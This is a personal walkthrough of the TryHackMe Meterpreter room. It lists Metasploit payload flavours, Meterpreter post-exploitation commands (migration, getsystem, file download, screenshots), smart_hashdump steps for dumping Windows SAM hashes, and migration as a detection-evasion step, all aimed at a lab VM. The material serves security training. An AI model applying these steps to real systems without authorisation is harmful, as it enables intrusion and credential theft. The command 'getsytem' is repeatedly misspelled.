# TryHackMe: Metasploit: Meterpreter
> Room URL: https://tryhackme.com/room/meterpreter
> Date completed: 2026‑12‑24
> Difficulty: Easy
> Category: Cyber Security 101 / Metasploit‑Meterpreter‑Post‑Exploitation‑In‑Memory‑Payload

## Room Goal
Deep‑dive into **Meterpreter**, Metasploit’s flagship in‑memory post‑exploitation payload. Understand different Meterpreter flavours, core built‑in commands, filesystem / system / network operations, process manipulation, migration, getuid/getsystem, screenshot, dumping credentials. Complete hands‑on post‑exploitation challenge on deployable lab VM. Meterpreter runs in memory (stage payload), minimal disk artefacts, valuable for red‑team operations.

## Prerequisites
- Completed **Metasploit: Introduction** and **Metasploit: Exploitation**
- Understand Metasploit sessions, `multi/handler`, staged payload concept
- Lab: AttackBox + deployable target VM (`MACHINE_IP`); gain Meterpreter session to complete challenge.

## Tasks Breakdown (step‑by‑step room workflow)

### Task 1 — Introduction to Meterpreter
- Room overview: Meterpreter is Metasploit’s advanced, in‑memory post‑exploitation payload. It is a **staged payload**, injected into target process memory; writes minimal artefacts to disk, makes forensic investigation harder for defenders.
> Key advantages of Meterpreter:
> 1. Resides in target **memory (RAM)**, not written to disk by default.
> 2. Provides rich set of built‑in post‑exploitation commands (no need to drop separate EXE binaries).
> 3. Supports process migration, privilege escalation, credential dumping, file transfers, screenshots etc.
> 4. Cross‑platform support (Windows, Linux, macOS).

- Learning Objectives:
  - Different Meterpreter flavours
  - Master core Meterpreter built‑in commands
  - Perform post‑exploitation actions: file operations, process management, privilege escalation, screenshot, credential dumping
  - Complete hands‑on post‑exploitation challenge against lab VM
- Deploy lab VM; mark task finished.

### Task 2 — Meterpreter Flavors
Meterpreter builds exist for multiple OS / architecture combinations; you must match payload architecture to target system.

Common Meterpreter payload examples:
| Payload Path | Description |
|---|---|
| `windows/meterpreter/reverse_tcp` | 32‑bit Windows reverse TCP staged Meterpreter |
| `windows/x64/meterpreter/reverse_tcp` | **64‑bit Windows reverse TCP Meterpreter (very common)** |
| `linux/x64/meterpreter/reverse_tcp` | 64‑bit Linux Meterpreter |
| `php/meterpreter/reverse_tcp` | PHP‑based Meterpreter |

> Important distinction:
- `reverse_tcp`: Target connects back to your attacker machine (most frequently used).
- `bind_tcp`: Target opens listening port; attacker initiates connection to target (less common, often blocked by firewall).

> If you use wrong architecture payload (e.g. 32‑bit payload on 64‑bit Windows), you can still migrate to matching 64‑bit process later with `migrate` command inside Meterpreter.
- Answer flavour knowledge‑check questions; mark task done.

### Task 3 — Meterpreter Commands
Meterpreter command categories.

#### 📁 File‑System Commands (similar to shell but Meterpreter native)
```meterpreter
pwd             # print current working directory on target
ls              # list directory contents
cd              # change directory
cat file.txt    # read file content
download file.txt # pull file FROM target TO AttackBox
upload /attacker/path/file.txt C:\target\path # push file TO target
mkdir testdir   # create folder
rm file.txt     # delete file
```

#### 🖥️ System / Information Gathering
```meterpreter
getuid          # show current user context running meterpreter
getsytem        # attempt privilege escalation to NT AUTHORITY\SYSTEM (Windows only)
sysinfo         # get target OS, build, architecture info
screenshot      # take screenshot of target desktop, saves to attacker disk
```

#### ⚙️ Process & Memory Commands
```meterpreter
ps              # list running processes on target
migrate <PID>   # migrate meterpreter into another running process PID
getpid          # show Meterpreter’s current process ID
kill <PID>      # terminate remote process
```
> `migrate`: Inject Meterpreter into another running process. Useful for:
> 1. Spawning a stable process (if original exploit process may crash).
> 2. Switch from 32‑bit → 64‑bit process to match OS architecture.
> 3. Evading detection by moving out of exploited process.

#### 📡 Network Commands
```meterpreter
ipconfig        # show target network interfaces
route           # view target routing table
portfwd         # port forwarding
```

#### 📜 Help & Session control
```meterpreter
help            # show full meterpreter help menu
background      # (or CTRL+Z) background meterpreter session back to msfconsole
```

> Note: Meterpreter commands run inside the `meterpreter >` prompt, **not standard cmd/bash shell**. If you want native OS shell: type `shell` to drop to target operating‑system command prompt. Type `exit` to return back to meterpreter prompt.

Lab workflow:
1. Once Meterpreter session obtained, practice file, system, process commands against lab target.
2. Try `getuid`, `sysinfo`, `ps`, `migrate`, `screenshot`, `download` to retrieve files.
- Answer command‑related lab‑questions; mark task complete.

### Task 4 — Post‑Exploitation with Meterpreter
Two major post‑exploitation approaches with Meterpreter:
1. **Native Meterpreter built‑in commands** (covered Task 3).
2. **Load Metasploit post‑modules**: run from *msfconsole* against an existing Meterpreter session (`sessions -i X` or `use post/... SESSION=X`).

#### Useful Windows post‑modules examples (msfconsole context, not meterpreter prompt):
```msf6
# Dump SAM local user credentials
use post/windows/gather/smart_hashdump
set SESSION 1
run

# Enumerate logged‑on users
use post/windows/gather/enum_logged_on_users
run
```

> `smart_hashdump`: Dumps local Windows SAM database hashes. Requires high privileges (SYSTEM). If you are normal user run `getsytem` inside meterpreter first to attempt escalation.

Lab workflow:
1. Inside meterpreter try `getsystem` to escalate privileges.
2. Background session with `background`.
3. Load post‑gather modules, set correct SESSION id, `run` to dump hashes / enumerate users.
- Answer post‑exploitation concept‑check; mark task finished.

### Task 5 — Post‑Exploitation Challenge
Hands‑on challenge lab steps:
1. Gain Meterpreter session against the lab VM (via exploit / handler + msfvenom payload).
2. Use `sysinfo` to inspect target system details.
3. Enumerate running processes with `ps`.
4. Migrate Meterpreter to a stable process.
5. Attempt privilege escalation using `getsytem`.
6. Search filesystem to locate the challenge flag file.
7. `download` the flag file back to AttackBox or use `cat` to read flag content.
8. Submit the flag answer.
> Tips: You may need to traverse directories, look in user Desktop or Documents folders.
- Solve challenge and submit flag; mark task done.

## What I Learned
- **Meterpreter**: In‑memory staged Metasploit payload, minimal disk artefacts. Preferred post‑exploitation agent.
- Multiple Meterpreter flavours exist for different OS / CPU architectures (x86 / x64 Windows, Linux, PHP). Mismatched architecture can be fixed using `migrate` to another process PID.
- Reverse_tcp payload: target connects back to attacker machine; bind_tcp: attacker connects to target listening port.
- Core meterpreter commands:
  - File operations: `ls`, `pwd`, `cat`, `download`, `upload` for file transfer between attacker‑target.
  - System info: `getuid` (current user), `sysinfo`, `getsytem`(Windows privilege escalation), `screenshot`.
  - Process: `ps` list processes, `migrate PID` inject meterpreter into another remote process.
  - `shell`: drop to native OS command‑line; `exit` returns to meterpreter prompt.
- Two post‑exploitation methods: built‑in meterpreter commands OR Metasploit post‑modules run from msfconsole using session ID.
- `smart_hashdump` post‑module dumps Windows SAM credential hashes; requires SYSTEM privileges (success from `getsytem`).
- `background` / CTRL+Z backgrounds meterpreter session back to msfconsole without closing the session.

## Challenges & Observations
> - Meterpreter lives in memory; if target machine reboots you lose session.
> - Wrong architecture payload → use `migrate` to jump to matching‑bit‑ness running process on target.
> - `getsytem` does not always succeed; multiple escalation techniques are attempted, some may fail on patched Windows.
> - Remember difference between meterpreter prompt (`meterpreter >`) and msfconsole prompt (`msf6 >`). Post‑modules are executed in msfconsole, not meterpreter shell.
> - `download` / `upload` are Meterpreter native file transfer commands — no need for SMB/FTP on target host.

## Useful Notes
> Meterpreter Cheat‑Sheet
```meterpreter
# System info
getuid
sysinfo
getsystem
screenshot

# File operations
pwd
ls
cat secret.txt
download C:\Users\victim\Desktop\flag.txt
upload ./localfile.exe C:\Temp\

# Process management
ps
getpid
migrate 1234
kill 5678

# Network
ipconfig
route

# Shell & session
shell
exit
background      # CTRL+Z equivalent
help
```
```msfconsole
# Post‑module example (msfconsole prompt, session in background)
use post/windows/gather/smart_hashdump
set SESSION 1
run
```

> Common payloads
- `windows/x64/meterpreter/reverse_tcp`
- `linux/x64/meterpreter/reverse_tcp`

## Personal Takeaways
> Meterpreter is the workhorse for Metasploit post‑exploitation. Its in‑memory design reduces disk forensics traces, though modern EDR/XDR solutions can detect Meterpreter activity. Knowing when to use built‑in meterpreter commands versus msf post‑modules is essential. `migrate` and `getsytem` are two of the most impactful capabilities for red‑team engagements. Always remember sessions are volatile and will die upon target reboot.
